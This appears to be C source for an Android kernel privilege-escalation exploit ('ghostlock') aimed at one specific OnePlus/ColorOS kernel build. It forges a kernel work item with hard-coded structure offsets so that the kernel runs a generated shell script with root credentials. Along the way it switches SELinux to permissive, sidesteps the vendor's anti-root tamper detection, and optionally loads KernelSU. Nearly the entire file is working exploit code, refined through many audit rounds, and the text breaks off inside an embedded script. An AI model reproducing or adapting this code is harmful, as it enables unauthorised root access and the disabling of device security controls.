/*
 * umh_root.c — UMH root via fake work_struct injection into system_unbound_wq
 *
 * Ported from JoinChang/ghostlock-oneplus (same kernel build
 * 6.6.89-android15-8-gf4dc45704e54-abogki446052083-4k — offsets verified
 * against our live kallsyms dump).
 *
 * The kernel's worker thread calls call_usermodehelper_exec_work() on the
 * fake work, which forks /system/bin/sh with ROOT creds (kernel-thread
 * init_cred) — no setuid/setenforce syscall ever fires, so the ColorOS
 * anti-root hook never sets the tamper tag (no watchdog reboot, no app
 * kills at startup).
 *
 * ADDRESS CLASS (PKJ110): workqueue structs live in kernel image .data —
 * MUST use configfs (pipe read of image pages panics). The fake
 * structures live on page_base (physmap slab page) — pipe is fine.
 */

#include "common.h"

/*
 * round 32 (UMH-F1, common.h dirty-page protocol), tightened by round 35
 * (UMH-F1c): 1 on EVERY failure path of an UMH injection once the worklist
 * link has been attempted (link_attempted) — whether a link write failed or
 * only half landed, the head reads back self-linked, the head was repaired
 * best-effort (write + readback), or SELinux was left permissive. No unlocked
 * observation (a self-linked head, or a repaired head read back) proves the
 * sprayed page clean: a worker may already have dequeued the fake work, its
 * UMH child may still be reading the page, and the pwq counters may still be
 * decremented. After link_attempted, fail_unlink only repairs the worklist
 * head best-effort: linked stays 1 (SELinux stays permissive), the pwq
 * counters are NOT rolled back, and the root script is left in place.
 * install_umh_root() clears the flag at entry. A failure BEFORE any link
 * attempt (validation, pool busy, pwq state, script write) is still clean
 * (flag 0). While 1 the caller must not reuse the page or run the cred-patch
 * fallback; main.c reports ROOT_VERDICT=UMH_PAGE_DIRTY and returns 11.
 * The success paths (return 1 / return 2) do not set it; return 2 is
 * unconfirmed, not dirty. Dirty is NOT success.
 */
int umh_page_dirty = 0;

#define UMH_SCRIPT_PATH "/data/local/tmp/.ghostlock_root.sh"

/* Page layout: fake subprocess_info and umh data on the reclaimed page,
 * in the gap between the fops table (0x1000+) and fake_w0 (0x2220). */
#define UMH_WORK_OFF 0x2000
#define UMH_DATA_OFF 0x2080

/* Workqueue internal struct offsets (kernel-internal, stable across 6.x) */
#define WQ_DFL_PWQ_OFF 0xb0
#define PWQ_POOL_OFF 0x00
#define PWQ_WQ_OFF 0x08
#define PWQ_WORK_COLOR_OFF 0x10
#define PWQ_REFCNT_OFF 0x18
#define PWQ_NR_IN_FLIGHT_OFF 0x1c
#define PWQ_NR_ACTIVE_OFF 0x5c
#define PWQ_MAX_ACTIVE_OFF 0x60
#define POOL_WORKLIST_OFF 0x28
#define POOL_NR_IDLE_OFF 0x3c
#define WORK_DATA_OFF 0x00
#define WORK_ENTRY_OFF 0x08
#define WORK_FUNC_OFF 0x18

/* Kernel subprocess_info layout (mirrors include/linux/umh.h) */
struct umh_subprocess_info {
  uint8_t work[48];
  uint64_t complete;
  uint64_t path;
  uint64_t argv;
  uint64_t envp;
  int32_t wait;
  int32_t retval;
  uint64_t init;
  uint64_t cleanup;
  uint64_t data;
};

struct umh_completion {
  uint32_t done;
  uint32_t pad0;
  uint32_t lock;
  uint32_t pad1;
  uint64_t next;
  uint64_t prev;
};

struct umh_kernel_data {
  struct umh_completion completion;
  char sh_path[64];
  char sh_argv0[16];
  char script_path[256];
  uint64_t argv[4];
  uint64_t envp[1];
};

/*
 * AUDIT M-19 (round 2 follow-up, 2026-12-05): these two structures MIRROR
 * kernel layouts that we do not control. If either drifts (upstream adds a
 * subprocess_info field, oplus adds an ANDROID_KABI_RESERVE slot, or someone
 * edits a member here) the fake objects silently overrun into the next object
 * on the page — in particular into the fake rt_mutex_waiter at W0_OFF, which
 * would corrupt the pselect() primitive we are already exploiting.
 *
 * The page budget is thin (see the asserts below): 16 B between the fake
 * subprocess_info and the UMH data, and only 8 B between the UMH data and
 * W0_OFF. Encode the budget so the next edit fails the BUILD instead of the
 * device.
 *
 * Layout facts verified 2026-12-06 against this kernel:
 *   - include/linux/workqueue.h: struct work_struct = atomic_long_t(8) +
 *     list_head(16) + work_func_t(8) = 32 B, plus ANDROID_KABI_RESERVE(1)(2)
 *     = 16 B because CONFIG_ANDROID_KABI_RESERVE=y → 48 B.
 *   - CONFIG_DEBUG_LOCK_ALLOC is NOT set on this build (checked
 *     /proc/config.gz), so work_struct has no lockdep_map → work[48] is exact.
 */
_Static_assert(sizeof(struct umh_subprocess_info) == 112,
               "subprocess_info mirror drifted from the kernel layout");
_Static_assert(offsetof(struct umh_subprocess_info, work) == 0,
               "subprocess_info.work must be the first member");
_Static_assert(offsetof(struct umh_subprocess_info, retval) == 84,
               "subprocess_info.retval offset drifted (read back after exec)");
_Static_assert(sizeof(struct umh_kernel_data) == 408,
               "umh_kernel_data mirror drifted from the fake page layout");
_Static_assert(offsetof(struct umh_kernel_data, completion) == 0,
               "umh_kernel_data.completion must be the first member");
/* Page budget: the fake objects must not collide with each other or with the
 * fake rt_mutex_waiter at W0_OFF. */
_Static_assert(UMH_WORK_OFF + sizeof(struct umh_subprocess_info) <=
                   UMH_DATA_OFF,
               "fake subprocess_info overruns the UMH data area");
_Static_assert(UMH_DATA_OFF + sizeof(struct umh_kernel_data) <= W0_OFF,
               "fake UMH data overruns the fake rt_mutex_waiter at W0_OFF");

/* --- Image-vs-slab address-aware helpers -------------------------------- */

static int umh_target_is_image(uintptr_t target) {
  /* kernel image (KASLR range) → configfs; physmap (0xffffff80..) → pipe */
  if (!kaslr_done) {
    return 0;
  }
  return target >= kaslr_base && target < kaslr_base + 0x3000000ULL;
}

static int umh_read_data(int fd, uintptr_t target, void *data, size_t len) {
  if (umh_target_is_image(target)) {
    return kernel_read_data(fd, target, data, len) == (ssize_t)len;
  }
  if (pipe_phys_read_data(fd, target, data, len)) {
    return 1;
  }
  return kernel_read_data(fd, target, data, len) == (ssize_t)len;
}

static int umh_write_data(int fd, uintptr_t target, const void *data,
                          size_t len) {
  if (umh_target_is_image(target)) {
    return kernel_write_data(fd, target, data, len) == (ssize_t)len;
  }
  if (pipe_phys_write_data(fd, target, data, len)) {
    return 1;
  }
  return kernel_write_data(fd, target, data, len) == (ssize_t)len;
}

static uint64_t umh_read64(int fd, uintptr_t target) {
  uint64_t value = 0;
  umh_read_data(fd, target, &value, sizeof(value));
  return value;
}

static uint32_t umh_read32(int fd, uintptr_t target) {
  return (uint32_t)umh_read64(fd, target);
}

static int umh_write64(int fd, uintptr_t target, uint64_t value) {
  return umh_write_data(fd, target, &value, sizeof(value));
}

static int umh_write32(int fd, uintptr_t target, uint32_t value) {
  return umh_write_data(fd, target, &value, sizeof(value));
}

/* --- Wake idle workers via PTY alloc/dealloc (ghostlock parity) --------- */

static int wake_system_unbound(void) {
  char slave_name[128];
  int master_fd = posix_openpt(O_RDWR | O_NOCTTY | O_CLOEXEC);
  if (master_fd < 0 || grantpt(master_fd) != 0 || unlockpt(master_fd) != 0 ||
      ptsname_r(master_fd, slave_name, sizeof(slave_name)) != 0) {
    if (master_fd >= 0) {
      close(master_fd);
    }
    return 0;
  }
  int slave_fd = open(slave_name, O_RDWR | O_NOCTTY | O_CLOEXEC);
  if (slave_fd < 0) {
    close(master_fd);
    return 0;
  }
  int master_ok = close(master_fd) == 0;
  int slave_ok = close(slave_fd) == 0;
  return master_ok && slave_ok;
}

/*
 * AUDIT M-6 / L-6 (round 29): one predicate per env var, shared by the script
 * flags and the C-side watcher gate.
 *
 * GHOSTLOCK_MAGICA and GHOSTLOCK_NO_SWORDFISH are "starts with '1'" like the
 * rest of the exploit (root.c uses magica[0]=='1'), so values such as "10"
 * mean ON everywhere. GHOSTLOCK_SWORDFISH is the documented opt-in and is
 * enabled ONLY by the exact string "1" (fops.c / start.sh use strcmp), so a
 * typo like "10" must not silently enable the prop-writing watcher.
 */
static int umh_env_on(const char *name) {
  const char *v = getenv(name);
  return v && v[0] == '1';
}

static int umh_swordfish_enabled(void) {
  const char *v = getenv("GHOSTLOCK_SWORDFISH");
  return v && v[0] == '1' && v[1] == '\0';
}

/* --- Root script (runs as the UMH-spawned root sh) ---------------------- */

/*
 * Create a fresh 0755 script at `path` without following symlinks and
 * without ever truncating a file that someone else may have re-created
 * between our unlink and open (AUDIT H-6, 2026-12-05).
 *
 * /data/local/tmp is shell:shell 0771, so any shell-uid process can plant a
 * symlink or replace the file: a root-executed script there is a root-code-
 * execution primitive for anyone at that uid. We cannot make the directory
 * private, so we minimise the window and refuse to follow links.
 *
 * Returns the fd or -1.
 */
static int create_script_exclusive(const char *path) {
  unlink(path); /* drop any planted link/file first */
  int fd = open(path, O_WRONLY | O_CREAT | O_EXCL | O_NOFOLLOW | O_CLOEXEC,
                0700);
  if (fd < 0) {
    pr_warning("umh: cannot create %s errno=%d (refusing symlink)\n", path,
               errno);
    return -1;
  }
  return fd;
}

/*
 * AUDIT H-0 (round 2, 2026-12-05): the generated script used to do
 *   SEL_ORIG=$(cat /sys/fs/selinux/enforce)
 * to "remember" the original value. That is wrong: install_umh_root() writes
 * enforcing=0 BEFORE it wakes the worker, so by the time the script runs the
 * file already reads 0 — the script "restores" 0 and leaves the device
 * permissive. And on the UMH success path the script is the ONLY restorer
 * (install_child_root returns 1, so root.c's verified restore never runs).
 *
 * Fix: the parent knows the true original (read at line ~499) and injects it
 * as a literal. `sel_orig` is 0/1/0xff; for 0xff we emit an empty value so the
 * script leaves the flag alone rather than guessing.
 */
#include <ctype.h>
#include <sys/system_properties.h>

static int run_c_cmd_timeout(char *const argv[], int timeout_ms) {
  pid_t pid = fork();
  if (pid < 0) return -10;
  if (pid == 0) {
    int nd = open("/dev/null", O_RDWR);
    if (nd >= 0) {
      dup2(nd, 0);
      dup2(nd, 1);
      dup2(nd, 2);
      if (nd > 2) close(nd);
    }
    execv(argv[0], argv);
    _exit(127);
  }
  struct timespec ts0, ts1;
  clock_gettime(CLOCK_MONOTONIC, &ts0);
  for (;;) {
    int st = 0;
    pid_t w = waitpid(pid, &st, WNOHANG);
    if (w == pid) return WIFEXITED(st) ? WEXITSTATUS(st) : -11;
    if (w < 0 && errno != EINTR) return -12;
    clock_gettime(CLOCK_MONOTONIC, &ts1);
    long ms = (ts1.tv_sec - ts0.tv_sec) * 1000L +
              (ts1.tv_nsec - ts0.tv_nsec) / 1000000L;
    if (ms >= timeout_ms) break;
    usleep(50000);
  }
  kill(pid, SIGKILL);
  int st = 0;
  while (waitpid(pid, &st, 0) < 0 && errno == EINTR) {}
  return -13;
}

static int c_ksu_module_loaded(void) {
  FILE *mf = fopen("/proc/modules", "re");
  if (!mf) return 0;
  char line[512], name[64];
  int found = 0;
  while (fgets(line, sizeof(line), mf)) {
    if (sscanf(line, "%63s", name) == 1 && strcmp(name, "kernelsu") == 0) {
      found = 1;
      break;
    }
  }
  fclose(mf);
  return found;
}

static int c_read_enforce_fs(void) {
  int efd = open("/sys/fs/selinux/enforce", O_RDONLY | O_CLOEXEC);
  if (efd < 0) return -1;
  char c = 0;
  ssize_t n = read(efd, &c, 1);
  close(efd);
  if (n == 1 && (c == '0' || c == '1')) return c - '0';
  return -1;
}

static int c_safe_path_chars(const char *s) {
  if (!s || !*s) return 0;
  for (const unsigned char *p = (const unsigned char *)s; *p; p++) {
    if (isalnum(*p)) continue;
    if (*p == '/' || *p == '.' || *p == '_' || *p == '=' || *p == '-' ||
        *p == '+' || *p == '~') continue;
    return 0;
  }
  return 1;
}

static void resolve_ksud_path_c(char *out, size_t cap) {
  if (!out || cap == 0) return;
  out[0] = '\0';
  int pp[2] = {-1, -1};
  if (pipe2(pp, O_CLOEXEC) != 0) goto fallback;
  pid_t pid = fork();
  if (pid < 0) { close(pp[0]); close(pp[1]); goto fallback; }
  if (pid == 0) {
    close(pp[0]);
    dup2(pp[1], 1);
    if (pp[1] > 2) close(pp[1]);
    int nd = open("/dev/null", O_RDWR);
    if (nd >= 0) { dup2(nd, 2); if (nd > 2) close(nd); }
    char pmbin[] = "/system/bin/pm";
    char pm0[] = "pm", a1[] = "path", a2[] = "me.weishu.kernelsu";
    char *av[] = {pm0, a1, a2, NULL};
    execv(pmbin, av);
    _exit(127);
  }
  close(pp[1]);
  pp[1] = -1;
  int fl = fcntl(pp[0], F_GETFL);
  if (fl >= 0) fcntl(pp[0], F_SETFL, fl | O_NONBLOCK);
  char buf[1024];
  size_t got = 0;
  struct timespec ts0, ts1;
  clock_gettime(CLOCK_MONOTONIC, &ts0);
  for (;;) {
    clock_gettime(CLOCK_MONOTONIC, &ts1);
    long ms = (ts1.tv_sec - ts0.tv_sec) * 1000L +
              (ts1.tv_nsec - ts0.tv_nsec) / 1000000L;
    if (ms > 8000) break;
    if (got < sizeof(buf) - 1) {
      ssize_t n = read(pp[0], buf + got, sizeof(buf) - 1 - got);
      if (n > 0) got += (size_t)n;
    }
    if (got > 0 && memchr(buf, '\n', got)) break;
    usleep(50000);
  }
  buf[got] = '\0';
  kill(pid, SIGKILL);
  int st = 0;
  while (waitpid(pid, &st, 0) < 0 && errno == EINTR) {}
  close(pp[0]);
  char *nl = strchr(buf, '\n');
  if (nl) *nl = '\0';
  char *s = buf;
  while (*s == ' ' || *s == '\t') s++;
  if (strncmp(s, "package:", 8) == 0) s += 8;
  size_t sl = strlen(s);
  while (sl > 0 && (s[sl - 1] == '\r' || s[sl - 1] == '\n' || s[sl - 1] == ' ')) s[--sl] = '\0';
  char cand[768];
  char *slash = strrchr(s, '/');
  if (slash && strncmp(s, "/data/app/", 10) == 0) {
    size_t dl = (size_t)(slash - s);
    if (dl + sizeof("/lib/arm64/libksud.so") < sizeof(cand)) {
      memcpy(cand, s, dl);
      strcpy(cand + dl, "/lib/arm64/libksud.so");
      if (c_safe_path_chars(cand) && access(cand, F_OK) == 0) {
        snprintf(out, cap, "%s", cand);
        return;
      }
    }
  }
fallback:
  if (access("/data/adb/ksu/bin/ksud", F_OK) == 0 &&
      c_safe_path_chars("/data/adb/ksu/bin/ksud")) {
    snprintf(out, cap, "%s", "/data/adb/ksu/bin/ksud");
  }
}

static int write_root_script(uint8_t sel_orig) {
  int sfd = create_script_exclusive(UMH_SCRIPT_PATH);
  if (sfd < 0) {
    /* AUDIT H-0b: caller must NOT inject a work item pointing at a script we
     * failed to create (a shell-uid process can win the unlink/open race with
     * a regular file, and the kernel would then run THAT file as root). */
    return 0;
  }
  char sel_literal[8];
  if (sel_orig == 0 || sel_orig == 1) {
    snprintf(sel_literal, sizeof(sel_literal), "%u", (unsigned)sel_orig);
  } else {
    sel_literal[0] = '\0';
  }
  char sel_line[64];
  snprintf(sel_line, sizeof(sel_line), "SEL_ORIG=%s\n", sel_literal);
  /* Opt-in gates baked into the script: the kernel UMH execve's sh with an
   * empty environment, so the child's $ENV cannot see our getenv() values.
   * Default is pure in-memory root: no ksud late-load, no swordfish prop
   * writes, no persistent KSU daemon/modules surviving process exit. */
  /* AUDIT M-6 / L-6 (round 29): shared predicates, so this script and
   * fork_swordfish_watcher()/fops.c cannot disagree. MAGICA and
   * NO_SWORDFISH are prefix-"1" (root.c: magica[0]=='1'); SWORDFISH only
   * enables on the exact string "1". */
  int magica_on = umh_env_on("GHOSTLOCK_MAGICA");
  int sf_on = umh_swordfish_enabled() &&
              !umh_env_on("GHOSTLOCK_NO_SWORDFISH");
  char flags_line[64];
  snprintf(flags_line, sizeof(flags_line), "MAGICA=%d\nSF_ENABLE=%d\n", magica_on, sf_on);
  char ksud_path[512];
  resolve_ksud_path_c(ksud_path, sizeof(ksud_path));
  char ksud_line[560];
  snprintf(ksud_line, sizeof(ksud_line), "KSUD=%s\n", ksud_path[0] ? ksud_path : "");
  const char *script =
      "#!/system/bin/sh\n"
      "# Round 43 (R43-live): minimal UMH script. Never run ksud in same process group,\n"
      "# never run su/pm/getprop/setprop in u:r:kernel:s0. Spawn ksud in its own session\n"
      "# via setsid and exit immediately; C orchestrator (shell context) does the rest.\n"
      "SF=/data/local/tmp/ghostlock_swordfish.txt\n"
      "exec 9>>\"$SF\" 2>/dev/null\n"
      "PATH=/system/bin:/system/xbin:/vendor/bin:/product/bin\n"
      "export PATH\n"
      "restore_selinux() {\n"
      "  if [ \"$SEL_ORIG\" = 0 ] || [ \"$SEL_ORIG\" = 1 ]; then\n"
      "    echo \"$SEL_ORIG\" > /sys/fs/selinux/enforce 2>/dev/null\n"
      "  fi\n"
      "}\n"
      "echo \"script enter pid=$$ ts=${EPOCHREALTIME%.*}\" >&9 2>/dev/null\n"
      "read _sctx < /proc/self/attr/current 2>/dev/null\n"
      "echo \"script context=[${_sctx:-?}] ts=${EPOCHREALTIME%.*}\" >&9 2>/dev/null\n"
      "if [ \"$MAGICA\" = \"1\" ]; then\n"
      "  echo \"script magica ksud=[$KSUD] ts=${EPOCHREALTIME%.*}\" >&9 2>/dev/null\n"
      "  _km=0\n"
      "  while read -r _m _rest; do\n"
      "    [ \"$_m\" = \"kernelsu\" ] && _km=1 && break\n"
      "  done < /proc/modules 2>/dev/null\n"
      "  if [ \"$_km\" = \"0\" ] && [ -n \"$KSUD\" ] && [ -f \"$KSUD\" ]; then\n"
      "    ( /system/bin/setsid \"$KSUD\" late-load --package-name me.weishu.kernelsu --allow-shell </dev/null >/dev/null 2>&1 9>&- ) &\n"
      "    echo \"script ksud-spawned ts=${EPOCHREALTIME%.*}\" >&9 2>/dev/null\n"
      "  else\n"
      "    echo \"script ksud-skip loaded=$_km ts=${EPOCHREALTIME%.*}\" >&9 2>/dev/null\n"
      "  fi\n"
      "  rm -f -- \"$0\" 2>/dev/null\n"
      "  echo \"script umh-exit magica=1 ts=${EPOCHREALTIME%.*}\" >&9 2>/dev/null\n"
      "  exit 0\n"
      "fi\n"
      "restore_selinux\n"
      "read _enp < /sys/fs/selinux/enforce 2>/dev/null\n"
      "echo \"script RESULT ksu=0 sf=0 enforce=${_enp:-$SEL_ORIG} ts=${EPOCHREALTIME%.*}\" >&9 2>/dev/null\n"
      "echo \"script end ksu=0 sf=0 enforce=${_enp:-$SEL_ORIG} ts=${EPOCHREALTIME%.*}\" >&9 2>/dev/null\n"
      "rm -f -- \"$0\" 2>/dev/null\n"
      "exit 0\n";
  /*
   * AUDIT H-0 (round 2): splice the parent-supplied SEL_ORIG in right after
   * the shebang. Doing it at runtime keeps the big literal readable, and the
   * value is a single digit we format ourselves (no injection surface).
   */
  char full[8192];
  const char *shebang = "#!/system/bin/sh\n";
  size_t shebang_len = strlen(shebang);
  if (strncmp(script, shebang, shebang_len) == 0) {
    int n = snprintf(full, sizeof(full), "%.*s%s%s%s%s", (int)shebang_len, script,
                      sel_line, flags_line, ksud_line, script + shebang_len);
    if (n < 0 || (size_t)n >= sizeof(full)) {
      pr_warning("umh: root script too large for buffer (%d/%zu)\n", n,
                 sizeof(full));
      fsync(STDERR_FILENO);
      close(sfd);
      unlink(UMH_SCRIPT_PATH);
      return 0;
    }
  } else {
    int n = snprintf(full, sizeof(full), "%s%s%s%s", sel_line, flags_line,
                     ksud_line, script);
    if (n < 0 || (size_t)n >= sizeof(full)) {
      pr_warning("umh: root script too large for buffer (%d/%zu)\n", n,
                 sizeof(full));
      fsync(STDERR_FILENO);
      close(sfd);
      unlink(UMH_SCRIPT_PATH);
      return 0;
    }
  }
  /*
   * AUDIT H-0c (round 2, 2026-12-05): a short write used to be a warning only,
   * so a truncated script was still chmod 0755 and still got exec'd as root by
   * the kernel. Loop until everything is written, and treat failure as fatal
   * for this stage (unlink + refuse to inject).
   */
  size_t slen = strlen(full);
  size_t written = 0;
  while (written < slen) {
    ssize_t w = write(sfd, full + written, slen - written);
    if (w < 0) {
      if (errno == EINTR) {
        continue;
      }
      pr_warning("umh: write root script errno=%d — refusing to inject\n",
                 errno);
      fsync(STDERR_FILENO);
      close(sfd);
      unlink(UMH_SCRIPT_PATH);
      return 0;
    }
    if (w == 0) {
      break;
    }
    written += (size_t)w;
  }
  if (written != slen) {
    pr_warning("umh: short write of root script (%zu/%zu) — refusing to "
               "inject a truncated script\n", written, slen);
    fsync(STDERR_FILENO);
    close(sfd);
    unlink(UMH_SCRIPT_PATH);
    return 0;
  }
  if (fchmod(sfd, 0755) != 0) {
    pr_warning("umh: chmod root script errno=%d\n", errno);
  }
  close(sfd);
  return 1;
}

/* --- Swordfish auto-disable watcher (run175/176/177 lesson) -------------
 *
 * The UMH root script's setprop attempts run with the kernel sid; they were
 * never observable (kernel UMH children have no stdout) and never reliably
 * landed the props at 0. The ONLY path proven live is the manual one:
 * shell-domain process → /system/bin/su (u:r:ksu:s0) → setprop.
 *
 * DESIGN (fork-safety, audited 2026-08-18): the exploit process is
 * multi-threaded (waiter/owner/consumer pthreads are never joined), so a
 * fork() child must not call non-async-signal-safe functions (system(),
 * popen(), vsnprintf()) — libc locks held by sibling threads would be dead.
 * Therefore the child ONLY does open/dup2/close/setsid/execve/_exit and
 * exec's the shell script below; all retry/verify/log logic lives in the
 * script. The status file is TRUNCATED (O_TRUNC keeps the inode) by
 * ghostlock_sf_status_reset() BEFORE the UMH root script is queued — never
 * unlink()d — so the UMH script's already-open ">>" fd keeps pointing at the
 * same file and its verdict lines are not orphaned.
 *
 * Opt-in only: skipped by default and whenever GHOSTLOCK_NO_SWORDFISH=1.
 * Runs only when GHOSTLOCK_SWORDFISH=1 (typically paired with
 * GHOSTLOCK_MAGICA=1 so su -c is available). */

#define SWORDFISH_STATUS "/data/local/tmp/ghostlock_swordfish.txt"
#define SF_WATCH_SCRIPT "/data/local/tmp/.ghostlock_sf_watch.sh"

extern char **environ;

/*
 * AUDIT H-2 remain (round 3, 2026-12-06): truncate the shared status file
 * exactly ONCE per run, BEFORE the UMH root script is queued.
 *
 * Why it must be this early: the root script appends its own verdict lines
 * ("script pid=...", "script sf-done ...", "script RESULT ...") to the same
 * file. Resetting later — which is what fork_swordfish_watcher() used to do,
 * right after install_umh_root() returned success — wiped those lines,
 * because UMH_NO_WAIT only waits for kernel_execve() and the script was still
 * running. Diagnosing the swordfish path from that file was therefore
 * impossible; every run in ghostlock-run.log had zero "script RESULT" lines.
 *
 * O_TRUNC (not unlink) is deliberate: it keeps the inode, so a writer that
 * already has the file open keeps appending to the same file.
 *
 * Returns 1 when the file is fresh/absent afterwards, 0 when it could not be
 * opened (the run still proceeds — this is a diagnostic channel, not a
 * correctness gate).
 */
static int ghostlock_sf_status_reset(void) {
  /* round 32 (UMH-F4): O_NOFOLLOW — never follow a planted symlink at the
   * status path (the payload runs as shell; the file is a diagnostic gate). */
  int fd = open(SWORDFISH_STATUS,
                O_WRONLY | O_CREAT | O_TRUNC | O_CLOEXEC | O_NOFOLLOW, 0644);
  if (fd < 0) {
    pr_warning("umh: cannot reset status file %s errno=%d (diagnostics may be "
               "stale)\n", SWORDFISH_STATUS, errno);
    fsync(STDERR_FILENO);
    return 0;
  }
  close(fd);
  return 1;
}

/*
 * AUDIT H-2 / M-1 (round 29): fresh status-file parser for the UMH verdict.
 *
 * The old helper (umh_status_file_has) matched a needle anywhere in the cap-
 * ped 8 KiB window, including a stale "script RESULT" left by an earlier
 * run. This parser is only fed bytes written AFTER a baseline captured at
 * ghostlock_sf_status_reset() time (same inode, offset >= baseline size), and
 * it only accepts newline-terminated lines. A RESULT line counts only when a
 * complete "script end ..." line FOLLOWS it (AUDIT H-2 round 29: the shell
 * may be SIGKILLed right after a partial write).
 *
 * Never accepts on read error / replaced inode / truncation: absence of
 * fresh evidence is reported as absent, never as success.
 */
struct umh_sf_verdict {
  int result_seen;
  int end_seen;
  int saw_enter;
  int ksu;
  int sf;
  unsigned enforce;
  long ts;
  int end_ksu;
  int end_sf;
  unsigned end_enforce;
  long end_ts;
  int stale;
  char why[128];
};

static void umh_sf_poll(dev_t base_dev, ino_t base_ino, off_t base_size,
                        int base_ok, struct umh_sf_verdict *v) {
  memset(v, 0, sizeof(*v));
  v->why[0] = '\0';
  if (!base_ok) {
    v->stale = 1;
    snprintf(v->why, sizeof(v->why), "no freshness baseline");
    return;
  }
  int fd = -1;
  do {
    /* round 32 (UMH-F4): O_NOFOLLOW for the same symlink-planting reason. */
    fd = open(SWORDFISH_STATUS, O_RDONLY | O_CLOEXEC | O_NOFOLLOW);
  } while (fd < 0 && errno == EINTR);
  if (fd < 0) {
    v->stale = 1;
    snprintf(v->why, sizeof(v->why), "open errno=%d", errno);
    return;
  }
  struct stat st;
  int frc;
  do {
    frc = fstat(fd, &st);
  } while (frc != 0 && errno == EINTR);
  if (frc != 0) {
    v->stale = 1;
    snprintf(v->why, sizeof(v->why), "fstat errno=%d", errno);
    close(fd);
    return;
  }
  if (st.st_dev != base_dev || st.st_ino != base_ino) {
    v->stale = 1;
    snprintf(v->why, sizeof(v->why), "status file replaced (inode changed)");
    close(fd);
    return;
  }
  /* round 32 (UMH-F4): the status file must be a regular file (O_NOFOLLOW
   * already rejects a symlink; this also rejects a FIFO/device at that path). */
  if (!S_ISREG(st.st_mode)) {
    v->stale = 1;
    snprintf(v->why, sizeof(v->why), "status path is not a regular file");
    close(fd);
    return;
  }
  if (st.st_size < base_size) {
    v->stale = 1;
    snprintf(v->why, sizeof(v->why), "status file truncated below baseline");
    close(fd);
    return;
  }
  /* AUDIT R42: sliding tail window — read the LAST 64 KiB of bytes appended
   * since baseline so late RESULT/end lines are never missed when more than
   * 64 KiB was appended; skip a potentially partial first line. */
  off_t avail = st.st_size - base_size;
  off_t off = avail > 65536 ? st.st_size - 65536 : base_size;
  size_t want = (size_t)(st.st_size - off);
  char buf[65537];
  size_t len = 0;
  while (len < want) {
    ssize_t n = pread(fd, buf + len, want - len, off + (off_t)len);
    if (n < 0) {
      if (errno == EINTR) {
        continue;
      }
      v->stale = 1;
      snprintf(v->why, sizeof(v->why), "pread errno=%d", errno);
      close(fd);
      return;
    }
    if (n == 0) {
      break;
    }
    len += (size_t)n;
  }
  close(fd);
  buf[len] = '\0';
  size_t pos = 0;
  if (off > base_size) {
    char *nl0 = memchr(buf, '\n', len);
    if (!nl0) {
      return;
    }
    pos = (size_t)(nl0 - buf) + 1;
  }
  while (pos < len) {
    char *nl = memchr(buf + pos, '\n', len - pos);
    if (!nl) {
      break; /* incomplete trailing line: NOT evidence (H-2) */
    }
    *nl = '\0';
    char *line = buf + pos;
    size_t ll = (size_t)(nl - line);
    pos = (size_t)(nl - buf) + 1;
    if (ll > 0 && line[ll - 1] == '\r') {
      line[ll - 1] = '\0';
    }
    if (strncmp(line, "script enter ", 13) == 0) {
      v->saw_enter = 1;
    } else if (strncmp(line, "script RESULT ", 14) == 0) {
      int k = 0, s = 0, consumed = 0;
      unsigned e = 0;
      long tt = 0;
      if (sscanf(line, "script RESULT ksu=%d sf=%d enforce=%u ts=%ld%n", &k,
                 &s, &e, &tt, &consumed) == 4 &&
          consumed > 0) {
        const char *rest = line + consumed;
        while (*rest == ' ' || *rest == '\t') {
          rest++;
        }
        if (*rest == '\0' && !v->result_seen &&
            (k == 0 || k == 1) && (s == 0 || s == 1)) {
          /*
           * round 32 (UMH-F4): timestamp sanity. A RESULT with ts=0 or a
           * future timestamp (beyond a small clock-skew allowance) is not
           * fresh evidence this run produced it; reject the whole verdict
           * (stale + why) so the caller reports UNCONFIRMED, never success.
           */
          if (tt <= 0 || tt > (long)time(NULL) + 3600) {
            v->stale = 1;
            snprintf(v->why, sizeof(v->why),
                     "bad RESULT timestamp %ld (now=%ld)", tt,
                     (long)time(NULL));
            return;
          }
          v->result_seen = 1;
          v->ksu = k;
          v->sf = s;
          v->enforce = e;
          v->ts = tt;
        }
      }
    } else if (strncmp(line, "script end ", 11) == 0) {
      int k = 0, s = 0, consumed = 0;
      unsigned e = 0;
      long tt = 0;
      if (v->result_seen && !v->end_seen &&
          sscanf(line, "script end ksu=%d sf=%d enforce=%u ts=%ld%n", &k, &s,
                 &e, &tt, &consumed) == 4 &&
          consumed > 0) {
        const char *rest = line + consumed;
        while (*rest == ' ' || *rest == '\t') {
          rest++;
        }
        if (*rest == '\0' &&
            (k == 0 || k == 1) && (s == 0 || s == 1)) {
          /* round 32 (UMH-F4): end timestamp sanity — must be positive, not
           * before the RESULT ts, and not in the future (3600 s skew). */
          if (tt <= 0 || tt < v->ts || tt > (long)time(NULL) + 3600) {
            v->stale = 1;
            snprintf(v->why, sizeof(v->why),
                     "bad script-end timestamp %ld (RESULT ts=%ld now=%ld)",
                     tt, v->ts, (long)time(NULL));
            return;
          }
          v->end_seen = 1;
          v->end_ksu = k;
          v->end_sf = s;
          v->end_enforce = e;
          v->end_ts = tt;
        }
      }
    }
  }
}


/*
 * AUDIT H-2 (round 29): how long to wait for the script verdict after the
 * kernel reports execve succeeded. GHOSTLOCK_UMH_WAIT, strict integer 1..180
 * seconds; absent or invalid -> 90 (the default; round-28 default-path script
 * took ~53 s from execve to its first RESULT, so 3 s was never enough). The
 * budget starts when install_umh_root() observes retval==0, not at process
 * launch.
 */
static long umh_verify_wait_seconds(void) {
  const char *v = getenv("GHOSTLOCK_UMH_WAIT");
  if (!v || !v[0]) {
    return 90;
  }
  errno = 0;
  char *end = NULL;
  long n = strtol(v, &end, 10);
  if (errno != 0 || end == v || *end != '\0' || n < 1 || n > 180) {
    pr_warning("umh: invalid GHOSTLOCK_UMH_WAIT=%s (accepted 1..180) — "
               "using default 90\n", v);
    fsync(STDERR_FILENO);
    return 90;
  }
  return n;
}
static void write_sf_watch_script(void) {
  /*
   * AUDIT H-6 (2026-12-05): same symlink/planting concern as the root
   * script — this one is exec'd as `sh <path>` too. Create exclusively.
   */
  int sfd = create_script_exclusive(SF_WATCH_SCRIPT);
  if (sfd < 0) {
    return;
  }
  const char *script =
      "#!/system/bin/sh\n"
      "trap 'rm -f -- \"$0\"' EXIT\n"
      "SF=/data/local/tmp/ghostlock_swordfish.txt\n"
      "echo \"watcher pid=$$ start=$(date +%s) uid=$(id -u)\" >> \"$SF\"\n"
      "ok=0\n"
      "w=0\n"
      "has_su=0\n"
      "if [ -x /system/bin/su ]; then has_su=1; fi\n"
